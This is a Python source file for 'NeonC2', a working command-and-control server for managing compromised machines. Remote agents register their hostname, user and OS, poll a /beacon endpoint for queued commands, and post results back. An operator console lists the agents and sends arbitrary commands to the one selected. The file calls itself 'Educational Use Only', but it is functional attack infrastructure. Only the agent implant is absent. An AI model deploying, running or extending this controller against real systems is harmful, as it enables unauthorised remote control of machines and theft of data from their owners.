#!/usr/bin/env python3
"""NeonC2 - Command & Control Server Framework v1.0
Educational C2 framework: agent management, task queue, encrypted comms"""
import socket,threading,json,os,sys,time,base64,hashlib,secrets
from http.server import HTTPServer,BaseHTTPRequestHandler
from urllib.parse import urlparse,parse_qs
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m"

BANNER=f"{C}{B}\n  ██████╗██████╗\n  ██╔════╝╚════██╗  NeonC2 Framework v1.0\n  ██║      █████╔╝  Command & Control Server\n  ██║     ██╔═══╝   Educational Use Only\n  ╚██████╗███████╗\n   ╚═════╝╚══════╝{E}"

def xor_cipher(data,key):
    kb=key.encode() if isinstance(key,str) else key
    db=data.encode() if isinstance(data,str) else data
    return bytes(b^kb[i%len(kb)] for i,b in enumerate(db))

class Agent:
    def __init__(self,aid,ip,hostname,user,os_info):
        self.id=aid; self.ip=ip; self.hostname=hostname
        self.user=user; self.os_info=os_info
        self.last_seen=time.time(); self.tasks=[]; self.results=[]
        self.active=True
    def to_dict(self):
        return{"id":self.id,"ip":self.ip,"hostname":self.hostname,
               "user":self.user,"os":self.os_info,
               "last_seen":int(time.time()-self.last_seen),"tasks":len(self.tasks)}

agents={}; agent_lock=threading.Lock()
SECRET_KEY=secrets.token_hex(16)

class C2Handler(BaseHTTPRequestHandler):
    def log_message(self,fmt,*args): pass  # Suppress default logs
    def do_GET(self):
        parsed=urlparse(self.path); qs=parse_qs(parsed.query)
        path=parsed.path
        if path=="/beacon":
            aid=qs.get("id",[""])[0]
            with agent_lock:
                if aid in agents:
                    agents[aid].last_seen=time.time()
                    tasks=agents[aid].tasks.copy(); agents[aid].tasks=[]
                response=json.dumps({"tasks":tasks,"key":SECRET_KEY[:8]}).encode()
            self.send_response(200); self.send_header("Content-Type","application/json")
            self.end_headers(); self.wfile.write(response)
        elif path=="/register":
            new_id=secrets.token_hex(4)
            hostname=qs.get("h",["unknown"])[0]; user=qs.get("u",["?"])[0]
            os_info=qs.get("o",["?"])[0]; ip=self.client_address[0]
            with agent_lock: agents[new_id]=Agent(new_id,ip,hostname,user,os_info)
            print(f"\n{G}[+] New agent: {new_id}  {ip}  {hostname}  {user}@{os_info}{E}")
            self.send_response(200); self.end_headers()
            self.wfile.write(json.dumps({"id":new_id}).encode())
        else:
            self.send_response(404); self.end_headers(); self.wfile.write(b"404")
    def do_POST(self):
        length=int(self.headers.get("Content-Length",0))
        body=self.rfile.read(length)
        parsed=urlparse(self.path)
        if parsed.path=="/result":
            try:
                data=json.loads(body)
                aid=data.get("id",""); result=data.get("result","")
                with agent_lock:
                    if aid in agents:
                        agents[aid].results.append(result)
                        print(f"\n{C}[RESULT from {aid}]:{E}\n{result}\n")
            except: pass
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")

class NeonC2:
    def __init__(self,host="0.0.0.0",port=8080):
        self.host=host; self.port=port; self.server=None
    def start_server(self):
        self.server=HTTPServer((self.host,self.port),C2Handler)
        t=threading.Thread(target=self.server.serve_forever,daemon=True); t.start()
        print(f"{G}[+] C2 server on http://{self.host}:{self.port}{E}")
        print(f"{Y}[i] Agents beacon to /register then /beacon?id=<id>{E}")
    def show_agents(self):
        with agent_lock:
            if not agents: print(f"  {Y}No active agents{E}"); return
            print(f"\n  {'ID':<10} {'IP':<16} {'Host':<20} {'User':<12} {'Last Seen'}")
            print("  "+"-"*70)
            for a in agents.values():
                age=f"{int(time.time()-a.last_seen)}s ago"
                color=G if int(time.time()-a.last_seen)<60 else Y
                print(f"  {color}{a.id:<10}{E} {a.ip:<16} {a.hostname:<20} {a.user:<12} {age}")
    def task_agent(self,aid,cmd):
        with agent_lock:
            if aid in agents: agents[aid].tasks.append(cmd); print(f"{G}[+] Tasked {aid}: {cmd}{E}")
            else: print(f"{R}[-] Agent not found: {aid}{E}")
    def prompt(self):
        print(BANNER); self.start_server()
        print(f"\n{Y}[i] Commands: agents, use <id>, task <cmd>, exit{E}\n")
        current=None
        while True:
            try:
                pfx=f"{R}c2{E}({C}{current}{E})> " if current else f"{R}c2{E}> "
                cmd=input(pfx).strip()
                if not cmd: continue
                p=cmd.split(None,1); c=p[0]
                if c in("exit","quit"): break
                elif c=="agents": self.show_agents()
                elif c=="use" and len(p)>1: current=p[1]
                elif c=="task" and len(p)>1:
                    if current: self.task_agent(current,p[1])
                    else: print("Select agent with 'use <id>'")
                elif c=="back": current=None
                elif c=="help":
                    print("  agents  — list connected agents")
                    print("  use <id> — select agent")
                    print("  task <cmd> — send command to agent")
                    print("  back   — deselect agent")
            except(KeyboardInterrupt,EOFError): print(); break
        if self.server: self.server.shutdown()
        print(f"{C}[*] C2 server stopped.{E}")
if __name__=="__main__":
    import argparse
    ap=argparse.ArgumentParser(); ap.add_argument("-p","--port",type=int,default=8080)
    ap.add_argument("--host",default="0.0.0.0"); args=ap.parse_args()
    NeonC2(args.host,args.port).prompt()
